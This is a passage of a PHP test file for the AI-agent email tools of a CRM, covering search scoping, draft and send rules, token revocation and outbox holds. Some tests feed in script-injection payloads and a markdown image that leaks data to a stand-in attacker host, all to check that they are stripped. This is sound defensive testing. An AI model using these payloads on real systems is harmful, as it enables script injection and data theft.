    EmailBody::create(['email_id' => $email->id, 'body_html' => null, 'body_text' => 'The kumquat harvest is late this year']);

    expect(array_column(listedEmails($this->viewer, ['search' => 'pricing']), 'id'))->toBe([$email->id])
        ->and(listedEmails($this->viewer, ['search' => 'kumquat']))->toBe([]);
});

it('does not match a body word through a metadata share over a full email', function (): void {
    $email = ($this->emailFrom)($this->coworker, ['privacy_tier' => EmailPrivacyTier::FULL, 'subject' => 'Orchard update', 'snippet' => 'Notes from the grower']);
    EmailBody::create(['email_id' => $email->id, 'body_html' => null, 'body_text' => 'The kumquat harvest is late this year']);

    EmailShare::factory()->tier(EmailPrivacyTier::METADATA_ONLY)->create([
        'workspace_id' => $this->workspace->id,
        'email_id' => $email->id,
        'shared_with' => $this->viewer->id,
        'shared_by' => $this->coworker->id,
    ]);

    expect(array_column(listedEmails($this->viewer, ['search' => 'acme.test']), 'id'))->toBe([$email->id])
        ->and(listedEmails($this->viewer, ['search' => 'kumquat']))->toBe([]);
});

it('matches a body word of a teammate email shared in full', function (): void {
    $email = ($this->emailFrom)($this->coworker, ['privacy_tier' => EmailPrivacyTier::FULL, 'subject' => 'Orchard update', 'snippet' => 'Notes from the grower']);
    EmailBody::create(['email_id' => $email->id, 'body_html' => null, 'body_text' => 'The kumquat harvest is late this year']);

    expect(array_column(listedEmails($this->viewer, ['search' => 'kumquat']), 'id'))->toBe([$email->id]);
});

it('filters by thread', function (): void {
    $inThread = ($this->emailFrom)($this->viewer, ['thread_id' => 'thread-one']);
    ($this->emailFrom)($this->viewer, ['thread_id' => 'thread-two']);

    expect(array_column(listedEmails($this->viewer, ['thread_id' => 'thread-one']), 'id'))->toBe([$inThread->id]);
});

it('rejects a record type without its id', function (): void {
    RelaticleServer::actingAs($this->viewer)
        ->tool(ListEmailsTool::class, ['record_type' => 'people'])
        ->assertHasErrors();
});

it('shows bcc recipients of one email to the mailbox owner only', function (): void {
    $own = ($this->emailFrom)($this->viewer);
    $teammates = ($this->emailFrom)($this->coworker, ['privacy_tier' => EmailPrivacyTier::FULL]);

    foreach ([$own, $teammates] as $email) {
        EmailParticipant::query()->create([
            'email_id' => $email->id,
            'email_address' => 'hidden@acme.test',
            'name' => null,
            'role' => EmailParticipantRole::BCC,
        ]);
    }

    expect(collect(fetchedEmail($this->viewer, $own->id)['participants'])->pluck('role'))->toContain('bcc')
        ->and(collect(fetchedEmail($this->viewer, $teammates->id)['participants'])->pluck('role'))->not->toContain('bcc');
});

function emailToolData(User $user, string $tool, array $arguments = []): array
{
    $data = [];

    RelaticleServer::actingAs($user)
        ->tool($tool, $arguments)
        ->assertOk()
        ->assertStructuredContent(function (AssertableJson $json) use (&$data): AssertableJson {
            $data = $json->toArray();

            return $json->etc();
        });

    return $data;
}

function draftArguments(ConnectedAccount $account, array $overrides = []): array
{
    return [
        'connected_account_id' => $account->getKey(),
        'to' => ['client@acme.test'],
        'subject' => 'Next steps',
        'body' => "Hi Dana,\n\nHere is the **plan**.",
        ...$overrides,
    ];
}

it('lists only the caller own mailboxes, with whether each can send', function (): void {
    $receiveOnly = ConnectedAccount::withoutEvents(fn () => ConnectedAccount::factory()->withoutSend()->create([
        'workspace_id' => $this->workspace->id,
        'user_id' => $this->viewer->id,
    ]));

    $items = collect(emailToolData($this->viewer, ListEmailAccountsTool::class)['items'])->keyBy('id');

    expect($items->keys()->all())->toEqualCanonicalizing([$this->viewerAccount->id, $receiveOnly->id])
        ->and($items[$this->viewerAccount->id]['email'])->toBe($this->viewerAccount->email_address)
        ->and($items[$this->viewerAccount->id]['can_send'])->toBeTrue()
        ->and($items[$receiveOnly->id]['can_send'])->toBeFalse();
});

it('saves a private draft and sends nothing', function (): void {
    $data = emailToolData($this->viewer, CreateEmailDraftTool::class, draftArguments($this->viewerAccount, ['cc' => ['boss@acme.test']]));

    $draft = Email::query()->with(['body', 'participants'])->findOrFail($data['id']);

    expect($data['status'])->toBe('draft')
        ->and($draft->status)->toBe(EmailStatus::DRAFT)
        ->and($draft->privacy_tier)->toBe(EmailPrivacyTier::PRIVATE)
        ->and($draft->creation_source)->toBe(EmailCreationSource::MCP)
        ->and($draft->user_id)->toBe($this->viewer->id)
        ->and($draft->subject)->toBe('Next steps')
        ->and($draft->body->body_html)->toContain('<strong>plan</strong>')
        ->and($draft->participants->pluck('email_address', 'role.value')->sortKeys()->all())->toBe(['cc' => 'boss@acme.test', 'to' => 'client@acme.test'])
        ->and(Email::query()->where('status', EmailStatus::QUEUED)->count())->toBe(0);
});

it('stores a readable text copy and snippet of a draft', function (): void {
    $data = emailToolData($this->viewer, CreateEmailDraftTool::class, draftArguments($this->viewerAccount, [
        'body' => "Hi Dana,\n\nI'm sending the plan & the timeline.",
    ]));

    $draft = Email::query()->with('body')->findOrFail($data['id']);

    expect($draft->body->body_text)->toBe("Hi Dana,\n\nI'm sending the plan & the timeline.")
        ->and($draft->snippet)->toBe("Hi Dana, I'm sending the plan & the timeline.");
});

it('escapes raw html in a draft body', function (): void {
    $data = emailToolData($this->viewer, CreateEmailDraftTool::class, draftArguments($this->viewerAccount, [
        'body' => 'Hi <script>alert(1)</script> <img src=x onerror=alert(1)> **safe**',
    ]));

    $html = Email::query()->with('body')->findOrFail($data['id'])->body->body_html;

    expect($html)->not->toContain('<script')
        ->not->toContain('<img')
        ->toContain('<strong>safe</strong>');
});

it('keeps merge tags literal in a draft body', function (): void {
    $data = emailToolData($this->viewer, CreateEmailDraftTool::class, draftArguments($this->viewerAccount, [
        'body' => 'Dated {today} and {{ today }} and {first_name}',
    ]));

    $html = Email::query()->with('body')->findOrFail($data['id'])->body->body_html;

    expect(html_entity_decode(strip_tags($html)))->toBe('Dated {today} and {{ today }} and {first_name}')
        ->and($html)->not->toContain(now()->toFormattedDateString());
});

it('drops an unsafe link and keeps a single line break in a draft body', function (): void {
    $data = emailToolData($this->viewer, CreateEmailDraftTool::class, draftArguments($this->viewerAccount, [
        'body' => "Thanks,\nDana [click](javascript:alert(1)) [site](https://acme.test)",
    ]));

    $html = Email::query()->with('body')->findOrFail($data['id'])->body->body_html;

    expect($html)->not->toContain('javascript:')
        ->toContain('href="https://acme.test"')
        ->toContain("Thanks,<br />\nDana");
});

it('adds the mailbox default signature to a draft as a signature block', function (): void {
    $signature = EmailSignature::factory()->default()->create([
        'connected_account_id' => $this->viewerAccount->id,
        'workspace_id' => $this->workspace->id,
        'user_id' => $this->viewer->id,
        'content_html' => '<p>Dana, Acme</p>',
    ]);

    $data = emailToolData($this->viewer, CreateEmailDraftTool::class, draftArguments($this->viewerAccount));

    $html = Email::query()->with('body')->findOrFail($data['id'])->body->body_html;

    expect($html)->toContain('data-id="'.SignatureBlock::ID.'"')
        ->toContain((string) $signature->getKey())
        ->toContain(base64_encode('<p>Dana, Acme</p>'));
});

it('leaves the signature out when asked to, or when the mailbox has no default', function (): void {
    $without = emailToolData($this->viewer, CreateEmailDraftTool::class, draftArguments($this->viewerAccount));

    EmailSignature::factory()->default()->create([
        'connected_account_id' => $this->viewerAccount->id,
        'workspace_id' => $this->workspace->id,
        'user_id' => $this->viewer->id,
    ]);

    $optedOut = emailToolData($this->viewer, CreateEmailDraftTool::class, draftArguments($this->viewerAccount, ['include_signature' => false]));

    foreach ([$without['id'], $optedOut['id']] as $id) {
        expect(Email::query()->with('body')->findOrFail($id)->body->body_html)
            ->not->toContain('data-id="'.SignatureBlock::ID.'"');
    }
});

it('refuses a draft from a mailbox the caller does not own', function (): void {
    RelaticleServer::actingAs($this->viewer)
        ->tool(CreateEmailDraftTool::class, draftArguments($this->coworkerAccount))
        ->assertHasErrors(["Mailbox with ID [{$this->coworkerAccount->id}] not found."]);

    expect(Email::query()->where('status', EmailStatus::DRAFT)->count())->toBe(0);
});

it('refuses a draft in a mailbox that is disconnected', function (): void {
    $disconnected = ConnectedAccount::withoutEvents(fn () => ConnectedAccount::factory()->disconnected()->create([
        'workspace_id' => $this->workspace->id,
        'user_id' => $this->viewer->id,
    ]));

    RelaticleServer::actingAs($this->viewer)
        ->tool(CreateEmailDraftTool::class, draftArguments($disconnected))
        ->assertHasErrors(["Mailbox with ID [{$disconnected->id}] not found."]);

    expect(Email::query()->where('status', EmailStatus::DRAFT)->count())->toBe(0);
});

it('accepts a draft in a mailbox in the error state and lists it as unable to send', function (): void {
    $errored = ConnectedAccount::withoutEvents(fn () => ConnectedAccount::factory()->error()->create([
        'workspace_id' => $this->workspace->id,
        'user_id' => $this->viewer->id,
    ]));

    $data = emailToolData($this->viewer, CreateEmailDraftTool::class, draftArguments($errored));
    $items = collect(emailToolData($this->viewer, ListEmailAccountsTool::class)['items'])->keyBy('id');

    expect(Email::query()->findOrFail($data['id'])->connected_account_id)->toBe($errored->id)
        ->and($items[$errored->id]['can_send'])->toBeFalse();
});

it('refuses a draft in the caller own mailbox of another workspace and does not list it', function (): void {
    $elsewhere = ConnectedAccount::withoutEvents(fn () => ConnectedAccount::factory()->create([
        'workspace_id' => Workspace::factory()->create()->id,
        'user_id' => $this->viewer->id,
    ]));

    RelaticleServer::actingAs($this->viewer)
        ->tool(CreateEmailDraftTool::class, draftArguments($elsewhere))
        ->assertHasErrors(["Mailbox with ID [{$elsewhere->id}] not found."]);

    expect(array_column(emailToolData($this->viewer, ListEmailAccountsTool::class)['items'], 'id'))->toBe([$this->viewerAccount->id]);
});

it('threads a reply draft onto an email the caller may view', function (): void {
    $original = ($this->emailFrom)($this->viewer, ['rfc_message_id' => '<orig@acme.test>']);

    $data = emailToolData($this->viewer, CreateEmailDraftTool::class, draftArguments($this->viewerAccount, ['in_reply_to_email_id' => $original->id]));

    $draft = Email::query()->findOrFail($data['id']);

    expect($draft->in_reply_to)->toBe('<orig@acme.test>')
        ->and($draft->creation_source)->toBe(EmailCreationSource::REPLY);
});

it('stamps a reply draft as a plain assistant draft when the original has no message id to thread on', function (): void {
    $original = ($this->emailFrom)($this->viewer, ['rfc_message_id' => null, 'thread_id' => 'thread-1']);

    $data = emailToolData($this->viewer, CreateEmailDraftTool::class, draftArguments($this->viewerAccount, ['in_reply_to_email_id' => $original->id]));

    $draft = Email::query()->findOrFail($data['id']);

    expect($draft->in_reply_to)->toBeNull()
        ->and($draft->thread_id)->toBeNull()
        ->and($draft->creation_source)->toBe(EmailCreationSource::MCP);
});

it('refuses a reply draft aimed at an email the caller may not view', function (): void {
    $private = ($this->emailFrom)($this->coworker, ['privacy_tier' => EmailPrivacyTier::PRIVATE]);

    RelaticleServer::actingAs($this->viewer)
        ->tool(CreateEmailDraftTool::class, draftArguments($this->viewerAccount, ['in_reply_to_email_id' => $private->id]))
        ->assertHasErrors(["Email with ID [{$private->id}] not found."]);

    expect(Email::query()->where('status', EmailStatus::DRAFT)->count())->toBe(0);
});

it('refuses an empty draft', function (): void {
    RelaticleServer::actingAs($this->viewer)
        ->tool(CreateEmailDraftTool::class, ['connected_account_id' => $this->viewerAccount->id])
        ->assertHasErrors(['Cannot save an empty draft.']);
});

it('lists the mailbox and draft tools only for a token that holds the draft grant', function (): void {
    expect(listedToolNames($this->viewer, ['read', 'email:read']))
        ->not->toContain('create-email-draft-tool')
        ->not->toContain('list-email-accounts-tool')
        ->and(listedToolNames($this->viewer, ['read', 'email:draft']))
        ->toContain('create-email-draft-tool', 'update-email-draft-tool', 'delete-email-draft-tool', 'list-email-accounts-tool')
        ->not->toContain('list-emails-tool', 'send-email-draft-tool');
});

it('leaves the signature out of a draft that has no body', function (): void {
    EmailSignature::factory()->default()->create([
        'connected_account_id' => $this->viewerAccount->id,
        'workspace_id' => $this->workspace->id,
        'user_id' => $this->viewer->id,
    ]);

    $data = emailToolData($this->viewer, CreateEmailDraftTool::class, array_diff_key(draftArguments($this->viewerAccount), ['body' => true]));

    expect(Email::query()->with('body')->findOrFail($data['id'])->body->body_html)
        ->not->toContain('data-id="'.SignatureBlock::ID.'"');
});

it('refuses blank recipients in a draft', function (array $overrides): void {
    RelaticleServer::actingAs($this->viewer)
        ->tool(CreateEmailDraftTool::class, draftArguments($this->viewerAccount, ['subject' => null, 'body' => null, ...$overrides]))
        ->assertHasErrors();

    expect(Email::query()->where('status', EmailStatus::DRAFT)->count())->toBe(0);
})->with([
    'empty to' => [['to' => ['']]],
    'blank to' => [['to' => [' ']]],
    'empty cc' => [['cc' => ['']]],
    'empty bcc' => [['bcc' => ['']]],
]);

it('refuses an address over 255 characters in a draft', function (): void {
    RelaticleServer::actingAs($this->viewer)
        ->tool(CreateEmailDraftTool::class, draftArguments($this->viewerAccount, ['to' => [str_repeat('a', 250).'@acme.test']]))
        ->assertHasErrors(['The to.0 field must not be greater than 255 characters.']);

    expect(Email::query()->where('status', EmailStatus::DRAFT)->count())->toBe(0);
});

it('does not turn an unrelated runtime failure into a message for the client when drafting', function (): void {
    config(['app.debug' => false]);
    Email::creating(fn (): never => throw new ModelNotFoundException('internal detail'));

    RelaticleServer::actingAs($this->viewer)
        ->tool(CreateEmailDraftTool::class, draftArguments($this->viewerAccount))
        ->assertHasErrors(['An internal server error occurred.']);

    expect(Email::query()->where('status', EmailStatus::DRAFT)->count())->toBe(0);
});

it('replaces markdown images with their alt text in assistant bodies', function (string $image): void {
    $arguments = ['body' => "See {$image} and [site](https://acme.test)"];

    $draft = emailToolData($this->viewer, CreateEmailDraftTool::class, draftArguments($this->viewerAccount, $arguments));
    $sent = emailToolData($this->viewer, SendEmailTool::class, sendArguments($this->viewerAccount, $arguments));

    foreach ([$draft['id'], $sent['id']] as $id) {
        expect(Email::query()->with('body')->findOrFail($id)->body->body_html)
            ->not->toContain('<img')
            ->not->toContain('attacker.test')
            ->not->toContain('data:image')
            ->toContain('See chart and')
            ->toContain('<a href="https://acme.test">site</a>');
    }
})->with([
    'remote image' => ['![chart](https://attacker.test/p.png?d=secret)'],
    'data image' => ['![chart](data:image/png;base64,iVBORw0KGgo=)'],
]);

it('caps the nesting of a deeply nested body', function (): void {
    $data = emailToolData($this->viewer, CreateEmailDraftTool::class, draftArguments($this->viewerAccount, [
        'body' => str_repeat('>', 49_999).'x',
    ]));

    $html = Email::query()->with('body')->findOrFail($data['id'])->body->body_html;

    expect($data['status'])->toBe('draft')
        ->and(substr_count($html, '<blockquote'))->toBeLessThanOrEqual(20);
});

function toolCallOverHttp(User $user, array $abilities, string $tool, array $arguments): TestResponse
{
    auth()->forgetGuards();

    return test()
        ->withToken($user->createToken('call-'.Str::random(6), $abilities)->plainTextToken)
        ->postJson('/mcp', [
            'jsonrpc' => '2.0',
            'id' => 1,
            'method' => 'tools/call',
            'params' => ['name' => $tool, 'arguments' => $arguments],
        ]);
}

it('refuses a draft call from a token without the draft grant', function (): void {
    $response = toolCallOverHttp($this->viewer, ['read', 'email:read'], 'create-email-draft-tool', draftArguments($this->viewerAccount));

    expect($response->json('error.message'))->toBe('Tool [create-email-draft-tool] not found.')
        ->and(Email::query()->where('status', EmailStatus::DRAFT)->count())->toBe(0);
});

it('refuses a mailbox list call from a token without a draft or send grant', function (): void {
    $response = toolCallOverHttp($this->viewer, ['read', 'email:read'], 'list-email-accounts-tool', []);

    expect($response->json('error.message'))->toBe('Tool [list-email-accounts-tool] not found.')
        ->and($response->json('result'))->toBeNull();
});

it('lists the mailbox tool but not the draft tool for a token that holds only the send grant', function (): void {
    expect(listedToolNames($this->viewer, ['read', 'email:send']))
        ->toContain('list-email-accounts-tool')
        ->not->toContain('create-email-draft-tool');
});

it('reads an html-only email whose style block is very large', function (): void {
    $email = ($this->emailFrom)($this->viewer);

    EmailBody::query()->create([
        'email_id' => $email->id,
        'body_text' => null,
        'body_html' => '<html><head><title>Ignored title</title><style>'.str_repeat('a{b:c}', 300_000).'</style></head><body><p>Real message</p></body></html>',
    ]);

    expect(fetchedEmail($this->viewer, $email->id)['body_text'])->toBe('Real message');
});

it('keeps style and script source out of the text whatever the closing tag looks like', function (string $html): void {
    $email = ($this->emailFrom)($this->viewer);

    EmailBody::query()->create(['email_id' => $email->id, 'body_text' => null, 'body_html' => $html]);

    expect(fetchedEmail($this->viewer, $email->id)['body_text'])
        ->toContain('Hi')
        ->not->toContain('color:red')
        ->not->toContain('alert(');
})->with([
    'space before the closing bracket' => '<p>Hi</p><style>p{color:red}</style ><p>Body</p>',
    'unclosed style' => '<p>Hi</p><style>p{color:red}',
    'uppercase script' => '<p>Hi</p><SCRIPT>alert(1)</SCRIPT><p>Body</p>',
]);

it('separates table cells and line breaks in derived text', function (): void {
    $email = ($this->emailFrom)($this->viewer);

    EmailBody::query()->create([
        'email_id' => $email->id,
        'body_text' => null,
        'body_html' => '<table><tr><th>Name</th><th>Amount</th></tr><tr><td>Acme</td><td>$40</td></tr></table>First<br clear="all">Second&nbsp;&nbsp;line',
    ]);

    expect(fetchedEmail($this->viewer, $email->id)['body_text'])->toBe("Name Amount\nAcme $40\nFirst\nSecond line");
});

function agentEmailsDueAt(object $test, CarbonImmutable $sendsAt): void
{
    foreach (range(1, 10) as $number) {
        Email::factory()->outbound()->create([
            'workspace_id' => $test->workspace->id,
            'user_id' => $test->viewer->id,
            'connected_account_id' => $test->viewerAccount->getKey(),
            'status' => EmailStatus::QUEUED,
            'creation_source' => EmailCreationSource::MCP,
            'scheduled_for' => $sendsAt,
        ]);
    }
}

function agentLimitMessage(CarbonImmutable $nextSendsAt, string $opener = 'Not sent.'): string
{
    return "{$opener} This user already has 10 assistant emails due to go out in the next 24 hours, which is the most allowed at once. The next one leaves at {$nextSendsAt->utc()->format('H:i')} UTC ({$nextSendsAt->utc()->toIso8601ZuluString()}), and a slot opens then. Try again after that time, or ask the user to cancel a waiting email in Relaticle.";
}

function sendArguments(ConnectedAccount $account, array $overrides = []): array
{
    return [
        'connected_account_id' => $account->getKey(),
        'to' => ['client@acme.test'],
        'subject' => 'Next steps',
        'body' => "Hi Dana,\n\nHere is the **plan**.",
        ...$overrides,
    ];
}

function memberWithRole(Workspace $workspace, WorkspaceRole $role): User
{
    $user = User::factory()->create();
    $workspace->users()->attach($user, ['role' => $role->value]);
    $user->switchWorkspace($workspace);

    return $user->fresh();
}

function mailboxOf(User $user, Workspace $workspace): ConnectedAccount
{
    return ConnectedAccount::withoutEvents(fn () => ConnectedAccount::factory()->create([
        'workspace_id' => $workspace->id,
        'user_id' => $user->id,
    ]));
}

function sendOverHttp(User $user, array $abilities, string $tokenName, array $arguments): void
{
    auth()->forgetGuards();

    $response = test()
        ->withToken($user->createToken($tokenName, $abilities)->plainTextToken)
        ->postJson('/mcp', [
            'jsonrpc' => '2.0',
            'id' => 1,
            'method' => 'tools/call',
            'params' => ['name' => 'send-email-tool', 'arguments' => $arguments],
        ])
        ->assertOk();

    expect($response->json('error'))->toBeNull()
        ->and($response->json('result.isError'))->not->toBeTrue();
}

function runSendJob(Email $email): void
{
    new SendEmailJob($email->getKey())->handle(resolve(EmailSendingService::class), resolve(LinkEmailAction::class));
}

function connectedClient(User $user): Client
{
    $client = Client::query()->forceCreate([
        'id' => (string) Str::uuid(),
        'name' => 'Claude',
        'redirect_uris' => ['https://claude.ai/api/mcp/auth_callback'],
        'grant_types' => ['authorization_code', 'refresh_token'],
        'revoked' => false,
    ]);

    DB::table('oauth_access_tokens')->insert([
        'id' => Str::random(80),
        'user_id' => $user->getKey(),
        'client_id' => $client->getKey(),
        'workspace_id' => $user->current_workspace_id,
        'name' => 'Claude',
        'scopes' => '["mcp:use","email:send"]',
        'revoked' => false,
        'created_at' => now(),
        'updated_at' => now(),
        'expires_at' => now()->addDays(30),
    ]);

    return $client;
}

it('does not send an email once the access token that queued it is deleted', function (): void {
    sendOverHttp($this->viewer, ['read', 'email:send'], 'Desk Agent', sendArguments($this->viewerAccount));
    $email = Email::query()->where('creation_source', EmailCreationSource::MCP)->latest('id')->firstOrFail();

    $this->viewer->tokens()->delete();

    $factory = Mockery::mock(MailServiceFactoryInterface::class);
    $factory->shouldNotReceive('make');
    app()->instance(MailServiceFactoryInterface::class, $factory);

    runSendJob($email);

    expect($email->fresh())
        ->status->toBe(EmailStatus::FAILED)
        ->last_error->toBe(__('filament/notifications/email-send-failed.reasons.agent_connection_revoked'));
});

it('does not send an email once the access token that queued it has expired', function (): void {
    sendOverHttp($this->viewer, ['read', 'email:send'], 'Desk Agent', sendArguments($this->viewerAccount));
    $email = Email::query()->where('creation_source', EmailCreationSource::MCP)->latest('id')->firstOrFail();

    $this->viewer->tokens()->update(['expires_at' => now()->subMinute()]);

    $factory = Mockery::mock(MailServiceFactoryInterface::class);
    $factory->shouldNotReceive('make');
    app()->instance(MailServiceFactoryInterface::class, $factory);

    runSendJob($email);

    expect($email->fresh()->status)->toBe(EmailStatus::FAILED);
});

it('does not send an email an agent queued once its sender is demoted to viewer', function (): void {
    $member = memberWithRole($this->workspace, WorkspaceRole::Member);
    sendOverHttp($member, ['read', 'email:send'], 'Desk Agent', sendArguments(mailboxOf($member, $this->workspace)));
    $email = Email::query()->where('creation_source', EmailCreationSource::MCP)->latest('id')->firstOrFail();

    $this->workspace->users()->updateExistingPivot($member->getKey(), ['role' => WorkspaceRole::Viewer->value]);

    $factory = Mockery::mock(MailServiceFactoryInterface::class);
    $factory->shouldNotReceive('make');
    app()->instance(MailServiceFactoryInterface::class, $factory);

    runSendJob($email);

    expect($email->fresh())
        ->status->toBe(EmailStatus::FAILED)
        ->last_error->toBe(__('filament/notifications/email-send-failed.reasons.agent_send_not_allowed'));
});

it('sends an email an agent queued once its demoted sender retries it from the outbox', function (): void {
    $member = memberWithRole($this->workspace, WorkspaceRole::Member);
    sendOverHttp($member, ['read', 'email:send'], 'Desk Agent', sendArguments(mailboxOf($member, $this->workspace)));
    $email = Email::query()->where('creation_source', EmailCreationSource::MCP)->latest('id')->firstOrFail();
    $this->workspace->users()->updateExistingPivot($member->getKey(), ['role' => WorkspaceRole::Viewer->value]);
    runSendJob($email);

    $this->actingAs($member->fresh());
    Filament::setTenant($this->workspace);
    livewire(OutboxTable::class)
        ->filterTable('status_tab', 'failed')
        ->callAction(TestAction::make('retry')->table($email))
        ->assertNotified();

    $factory = Mockery::mock(MailServiceFactoryInterface::class);
    $factory->shouldReceive('make')->once()->andThrow(new RuntimeException('provider reached'));
    app()->instance(MailServiceFactoryInterface::class, $factory);

    expect(fn () => runSendJob($email->fresh()))->toThrow(RuntimeException::class, 'provider reached');
});

it('still sends an email an agent queued while its sender keeps the member role', function (): void {
    $member = memberWithRole($this->workspace, WorkspaceRole::Member);
    sendOverHttp($member, ['read', 'email:send'], 'Desk Agent', sendArguments(mailboxOf($member, $this->workspace)));
    $email = Email::query()->where('creation_source', EmailCreationSource::MCP)->latest('id')->firstOrFail();

    $factory = Mockery::mock(MailServiceFactoryInterface::class);
    $factory->shouldReceive('make')->once()->andThrow(new RuntimeException('provider reached'));
    app()->instance(MailServiceFactoryInterface::class, $factory);

    expect(fn () => runSendJob($email))->toThrow(RuntimeException::class, 'provider reached');
});

it('does not send an email once the connector that queued it is revoked', function (): void {
    $client = connectedClient($this->viewer);
    Passport::actingAs($this->viewer, [Registrar::OAUTH_SCOPE, 'email:send'], client: $client);
    $id = emailToolData($this->viewer, SendEmailTool::class, sendArguments($this->viewerAccount))['id'];

    resolve(RevokeOAuthConnector::class)->execute($this->viewer, (string) $client->getKey());

    $factory = Mockery::mock(MailServiceFactoryInterface::class);
    $factory->shouldNotReceive('make');
    app()->instance(MailServiceFactoryInterface::class, $factory);

    runSendJob(Email::query()->findOrFail($id));

    expect(Email::query()->findOrFail($id)->status)->toBe(EmailStatus::FAILED);
});

it('sends a retried email under the connection that retried it', function (): void {
    sendOverHttp($this->viewer, ['read', 'email:send'], 'Desk Agent', sendArguments($this->viewerAccount));
    $email = Email::query()->where('creation_source', EmailCreationSource::MCP)->latest('id')->firstOrFail();
    $this->viewer->tokens()->delete();
    $email->forceFill(['status' => EmailStatus::FAILED, 'last_error' => 'boom'])->save();

    $client = connectedClient($this->viewer);
    Passport::actingAs($this->viewer, [Registrar::OAUTH_SCOPE, 'email:send'], client: $client);
    emailToolData($this->viewer, RetryEmailTool::class, ['id' => $email->id]);

    $factory = Mockery::mock(MailServiceFactoryInterface::class);
    $factory->shouldReceive('make')->once()->andThrow(new RuntimeException('provider reached'));
    app()->instance(MailServiceFactoryInterface::class, $factory);

    expect(fn () => runSendJob($email->fresh()))->toThrow(RuntimeException::class, 'provider reached');
});

it('sends an email its owner retries from the outbox after the connection that queued it was revoked', function (): void {
    sendOverHttp($this->viewer, ['read', 'email:send'], 'Desk Agent', sendArguments($this->viewerAccount));
    $email = Email::query()->where('creation_source', EmailCreationSource::MCP)->latest('id')->firstOrFail();
    $this->viewer->tokens()->delete();
    runSendJob($email);

    $this->actingAs($this->viewer);
    Filament::setTenant($this->workspace);
    livewire(OutboxTable::class)
        ->filterTable('status_tab', 'failed')
        ->callAction(TestAction::make('retry')->table($email))
        ->assertNotified();

    $factory = Mockery::mock(MailServiceFactoryInterface::class);
    $factory->shouldReceive('make')->once()->andThrow(new RuntimeException('provider reached'));
    app()->instance(MailServiceFactoryInterface::class, $factory);

    expect(fn () => runSendJob($email->fresh()))->toThrow(RuntimeException::class, 'provider reached');
});

it('still sends an email while the connector that queued it is connected', function (): void {
    $client = connectedClient($this->viewer);
    Passport::actingAs($this->viewer, [Registrar::OAUTH_SCOPE, 'email:send'], client: $client);
    $id = emailToolData($this->viewer, SendEmailTool::class, sendArguments($this->viewerAccount))['id'];

    $factory = Mockery::mock(MailServiceFactoryInterface::class);
    $factory->shouldReceive('make')->once()->andThrow(new RuntimeException('provider reached'));
    app()->instance(MailServiceFactoryInterface::class, $factory);

    expect(fn () => runSendJob(Email::query()->findOrFail($id)))->toThrow(RuntimeException::class, 'provider reached');
});

it('queues the email and holds it for the configured window', function (): void {
    $this->viewer->update(['email_undo_seconds' => 5]);
    $this->travelTo(now()->startOfSecond());

    $data = emailToolData($this->viewer, SendEmailTool::class, sendArguments($this->viewerAccount, ['cc' => ['boss@acme.test']]));

    $email = Email::query()->with(['body', 'participants'])->findOrFail($data['id']);

    expect($data['status'])->toBe('queued')
        ->and($data['scheduled_for'])->toBe(now()->addSeconds(300)->toIso8601String())
        ->and($email->status)->toBe(EmailStatus::QUEUED)
        ->and($email->scheduled_for->equalTo(now()->addSeconds(300)))->toBeTrue()
        ->and($email->creation_source)->toBe(EmailCreationSource::MCP)
        ->and($email->user_id)->toBe($this->viewer->id)
        ->and($email->body->body_html)->toContain('<strong>plan</strong>')
        ->and($email->participants->where('role', EmailParticipantRole::TO)->pluck('email_address')->all())->toBe(['client@acme.test'])
        ->and($email->participants->where('role', EmailParticipantRole::CC)->pluck('email_address')->all())->toBe(['boss@acme.test']);
});

it('follows the hold length from config', function (): void {
    config(['email-integration.outbox.agent_send_hold_seconds' => 60]);
    $this->travelTo(now()->startOfSecond());

    $data = emailToolData($this->viewer, SendEmailTool::class, sendArguments($this->viewerAccount));

    expect(Email::query()->findOrFail($data['id'])->scheduled_for->equalTo(now()->addSeconds(60)))->toBeTrue();
});

it('releases a held email to the dispatcher only after the hold passes', function (): void {
    Bus::fake();
    $this->travelTo(now()->startOfSecond());

    $data = emailToolData($this->viewer, SendEmailTool::class, sendArguments($this->viewerAccount));

    $this->artisan('email:dispatch-outbox')->assertSuccessful();

    Bus::assertNotDispatched(SendEmailJob::class);
    expect(Email::query()->findOrFail($data['id'])->status)->toBe(EmailStatus::QUEUED);

    $this->travel(301)->seconds();

    $this->artisan('email:dispatch-outbox')->assertSuccessful();

    Bus::assertDispatched(SendEmailJob::class, 1);
    expect(Email::query()->findOrFail($data['id'])->status)->toBe(EmailStatus::SENDING);
});

it('shows a held email in the default view of its owner outbox', function (): void {
    $data = emailToolData($this->viewer, SendEmailTool::class, sendArguments($this->viewerAccount));
    $held = Email::query()->findOrFail($data['id']);

    $this->actingAs($this->viewer);
    Filament::setTenant($this->workspace);

    livewire(OutboxTable::class)
        ->assertCanSeeTableRecords([$held])
        ->filterTable('status_tab', 'scheduled')
        ->assertCanNotSeeTableRecords([$held]);
});

it('schedules email sent through rela like composer mail in the owner outbox', function (): void {
    $this->travelTo(now()->startOfSecond());

    $inUndoWindow = Email::factory()->outbound()->create([
        'workspace_id' => $this->workspace->id,
        'user_id' => $this->viewer->id,
        'connected_account_id' => $this->viewerAccount->getKey(),
        'status' => EmailStatus::QUEUED,
        'creation_source' => EmailCreationSource::CHAT,
        'scheduled_for' => now()->addSeconds(3),
    ]);

    $scheduled = Email::factory()->outbound()->create([
        'workspace_id' => $this->workspace->id,
        'user_id' => $this->viewer->id,
        'connected_account_id' => $this->viewerAccount->getKey(),
        'status' => EmailStatus::QUEUED,
        'creation_source' => EmailCreationSource::CHAT,
        'scheduled_for' => now()->addHour(),
    ]);

    $this->actingAs($this->viewer);
    Filament::setTenant($this->workspace);

    livewire(OutboxTable::class)
        ->assertCanSeeTableRecords([$inUndoWindow])
        ->assertCanNotSeeTableRecords([$scheduled])
        ->filterTable('status_tab', 'scheduled')
        ->assertCanSeeTableRecords([$scheduled])
        ->assertCanNotSeeTableRecords([$inUndoWindow]);
});

it('sends with the sender default sharing level', function (): void {
    $this->viewerAccount->forceFill(['sharing_tier' => EmailPrivacyTier::SUBJECT])->save();

    $data = emailToolData($this->viewer->fresh(), SendEmailTool::class, sendArguments($this->viewerAccount));

    expect(Email::query()->findOrFail($data['id'])->privacy_tier)->toBe(EmailPrivacyTier::SUBJECT);
});

it('keeps a sent email on its mailbox level when the owner lowers it later', function (): void {
    $this->viewerAccount->forceFill(['sharing_tier' => EmailPrivacyTier::FULL])->save();

    $data = emailToolData($this->viewer->fresh(), SendEmailTool::class, sendArguments($this->viewerAccount));

    resolve(SaveMailboxSharingTier::class)->execute($this->viewer, $this->viewerAccount->fresh(), EmailPrivacyTier::PRIVATE);

    $sent = Email::query()->findOrFail($data['id']);

